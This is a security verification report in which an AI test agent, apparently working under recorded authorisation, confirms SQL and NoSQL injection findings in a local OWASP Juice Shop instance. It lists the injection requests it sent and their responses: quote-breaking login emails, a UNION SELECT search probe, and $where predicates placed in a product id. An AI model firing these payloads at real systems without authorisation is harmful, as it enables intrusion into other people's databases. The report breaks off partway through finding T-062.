# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-21 20:03 UTC · AppSec Verifier 0.1.0a1 (b0c1f083, 2026-12-21) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-21 20:03 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 10/10 scheduled findings started (100%) · 11/13 runs including variants
- **Undecided** 2 no progress · 1 missing prerequisite · 1 insufficient evidence · 1 other (by attempt)
- **Test agent** 81 model calls · 667.22s · $2.3529 at API prices
- **Technical QA** 6 model calls · 79.29s · $0.4438 at API prices
- **Presentation** 13 model calls · 165.00s · $0.9205 at API prices
- **Evidence QA** 7 model calls · 69.08s · $0.6339 at API prices

## Summary

🟥 **5 verified** · 🟥 1 verified without exploit · 🟨 4 undecided · 10 of 110 findings selected

**Confirmed by assessment severity** 2 critical · 3 high

**Shown without exploit by assessment severity** 1 high

**Findings requiring review (2)**

- [T-008](#t-008) · 2 open evidence issues
- [T-035](#t-035) · Technical QA needs attention

**Coverage by category**

| Category | Selected | Tested | Verified | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- |
| SQL injection | 2 | 2 | 1 | 0 | 1 | 0 | 0 |
| NoSQL injection | 4 | 4 | 2 | 0 | 2 | 0 | 0 |
| Code injection | 3 | 3 | 3 | 0 | 0 | 0 | 0 |
| Template injection | 1 | 1 | 0 | 0 | 1 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit.

### SQL injection · 1 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-006](#t-006) · SQL injection in login authentication query — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided (2 variants) | [T-007](#t-007) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

### NoSQL injection · 2 of 4 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-033](#t-033) · NoSQL $where injection in product review lookup and order tracking | **🟠 High → 🔴 Critical** | The response followed the Verifier's fresh control values for the declared input. |
| 🟥 **Verified** | [T-062](#t-062) · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟠 High | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟨 Undecided | [T-034](#t-034) · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18 | 🟠 High | Prerequisite not met: the target did not show that The non-word-character stripping (challenge disabled) removes quotes/special chars from id, preventing predicate injection and producing an identical response regardless |
| 🟨 Undecided | [T-081](#t-081) · NoSQL operator injection — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 17, where control 'true #1' was refused (HTTP 403). |

### Code injection · 3 of 3 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** · 2 open evidence issues | [T-008](#t-008) · Server-side eval of user profile username — routes/userProfile.ts:65 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |
| 🟥 **Verified** | [T-050](#t-050) · Stored username evaluated with eval in profile page — routes/userProfile.ts:65 | **🟠 High → 🔴 Critical** | Each control's freshly computed result appeared in its own answer. |
| 🟥 Verified without exploit | [T-049](#t-049) · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23 | 🟠 High | Fresh unknown names in the declared input raised an evaluation error that names the language knows did not. |

### Template injection · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided · Technical QA needs attention | [T-035](#t-035) · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | Agent's assessment: Source confirms an eval()-based template injection sink at routes/userProfile.ts:65 when username matches /#{(.*)}/ and the usernameXssChallenge gate is enabled. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

Ratings changed after verification: [T-033](#t-033) confirmed with a checked proof: likelihood Medium → High, severity High → Critical; [T-050](#t-050) confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

## Tested findings

### SQL injection

<a id="t-006"></a>
#### 🟥 T-006 · SQL injection in login authentication query — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-006)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 20:06 UTC | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png)

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-9195e456f4b3ceee-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 4. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 11, 12, 13, 14.

```text
Test agent's account: An unauthenticated attacker sends a single quote in the login email field; the backend SQL query breaks with an engine error, while a balanced double-quote (two quotes) in the same field is treated as ordinary, non-breaking input, proving the raw SQL string is built by unsafe string concatenation of the email value.
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: POST login with unbalanced quote in email breaks SQL parsing
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf42367d92@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: POST login with balanced double-quote in email parses normally
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf42367d92@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of unbalanced quote attempt, same break confirmed
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf42367d92@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of balanced quote attempt, same non-break confirmed
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf42367d92@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 5** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 7** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf42367d92@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-006-9195e456f4b3ceee-exchanges.json`, `evidence/T-006-9195e456f4b3ceee-poc.har`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

<a id="t-007"></a>
#### 🟨 T-007 · SQL injection in product search query — routes/search.ts:23

**Undecided** · confidence unavailable · 🔴 Critical, unchanged

**Limits:** 2 of 2 variants tested. The evidence does not establish a conclusive result for this finding.

[test details](#details-t-007)

##### 🟨 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 20:04 UTC | [F-007](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-007) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| 7 | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| 8 | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| 9 | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| 10 | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| 11 | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 12 | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| 13 | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| 14 | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| 15 | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| 16 | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| 17 | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 20 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 21 | `GET /rest/products/search?q=%27++UNION+SELECT+NULL%2C%277ac579c9c6f4%27%7C%7C%2713e5a77df…` | anonymous | 500, 982 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 21, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 982 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 21, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-007-22b38d0181804489-poc.har`

##### 🟨 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 20:05 UTC | [F-007](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-007) |

**Why not confirmed:** Agent stuck: it kept repeating a step it had already taken. A new run may get further.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| 7 | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| 8 | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| 9 | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| 10 | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| 11 | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 12 | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| 13 | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| 14 | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| 15 | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| 16 | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| 17 | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 20 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 21 | `GET /rest/products/search?q=%27+UNION+SELECT+NULL%2C%2744dd3161ad66%27%7C%7C%27ca245aa9c6…` | anonymous | 500, 982 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 21, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 982 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 21, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-007-ceaec333adb60704-poc.har`

### NoSQL injection

<a id="t-033"></a>
#### 🟥 T-033 · NoSQL $where injection in product review lookup and order tracking

**Verified** · confidence medium · **🟠 High → 🔴 Critical**

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-033)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-21 20:07 UTC | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 9, 14: 2 entries; true condition, steps 10, 12, 15, 17: 2 entries; false condition, steps 11, 13, 16, 18: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 5 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 6 | `GET /rest/products/1%27%20%26%26%20%28289291%3D%3D%3D289291%29%20%26%26%20%271%27%3D%3D%2…` | anonymous | 500, 2552 bytes |
| **9** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **10** | `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D100237%29/reviews` | anonymous | 200, 395 bytes |
| **11** | `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D109137%29/reviews` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D100237%29/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D109137%29/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D100237%29/reviews` | anonymous | 200, 395 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D109137%29/reviews` | anonymous | 200, 30 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D100237%29/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D109137%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-1.png)

![Evidence image evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png](evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-2daf02f0b4f0df7b-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated attacker can inject arbitrary boolean JavaScript predicates into the product reviews id parameter, which is concatenated into a MongoDB $where expression. True predicates return the normal reviews list; false predicates return an empty list, proving the attacker controls query logic server-side.
```

**Normal request · step 9** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request for product 1 reviews returns two reviews.
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ","liked":true}
```

**Attack · step 10** · `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D100237%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected true predicate (100237===100237) still returns the same two reviews.
```

```http
GET /rest/products/1 && (100237===100237)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ","liked":true}
```

**Outcome · step 11** · `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D109137%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected false predicate (100237===109137) empties the result set, proving the predicate is evaluated server-side.
⟦GET /rest/products/1 && (100237===109137)/reviews HTTP/1.1⟧: Injected false predicate in id parameter
⟦{"status":"success","data":[]}⟧: Empty result proves predicate controls query logic
```

```http
⟦GET /rest/products/1 && (100237===109137)/reviews HTTP/1.1⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"status":"success","data":[]}⟧
```

**Control · step 12** · `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D100237%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Independent second true predicate (109137!==100237) again returns the two reviews.
```

```http
GET /rest/products/1 && (109137!==100237)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ","liked":true}
```

**Control · step 13** · `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D109137%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Independent second false predicate (109137!==109137) again returns an empty list.
```

```http
GET /rest/products/1 && (109137!==109137)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 14** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeated baseline confirms stable reference behaviour.
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ","liked":true}
```

**Attack · step 15** · `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D100237%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat of true predicate confirms consistent non-empty result.
```

```http
GET /rest/products/1 && (100237===100237)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ","liked":true}
```

**Outcome · step 16** · `GET /rest/products/1%20%26%26%20%28100237%3D%3D%3D109137%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of false predicate confirms consistent empty result.
```

```http
GET /rest/products/1 && (100237===109137)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 17** · `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D100237%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat of second true predicate pair.
```

```http
GET /rest/products/1 && (109137!==100237)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"ro3kfWZGnPMkHfNEJ","liked":true}
```

**Control · step 18** · `GET /rest/products/1%20%26%26%20%28109137%21%3D%3D109137%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of second false predicate pair.
```

```http
GET /rest/products/1 && (109137!==109137)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 13 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500, 2552 B · 200, 395 B · 200, 30 B

the agent said: "The id path param is concatenated unquoted into a $where JS numeric expression; a true predicate returns product reviews (nonempty data array), a false predicate returns empty data array."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-033-2daf02f0b4f0df7b-exchanges.json`, `evidence/T-033-2daf02f0b4f0df7b-poc.har`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟠 High → 🔴 Critical** | CWE-943 · injection | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

Cross-run key `routes/showproductreviews.ts|CWE-943`

<a id="t-062"></a>
#### 🟥 T-062 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-21 20:11 UTC | [F-062](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-062) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 7, 10: no engine error; syntax break '$regex', steps 6, 9: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

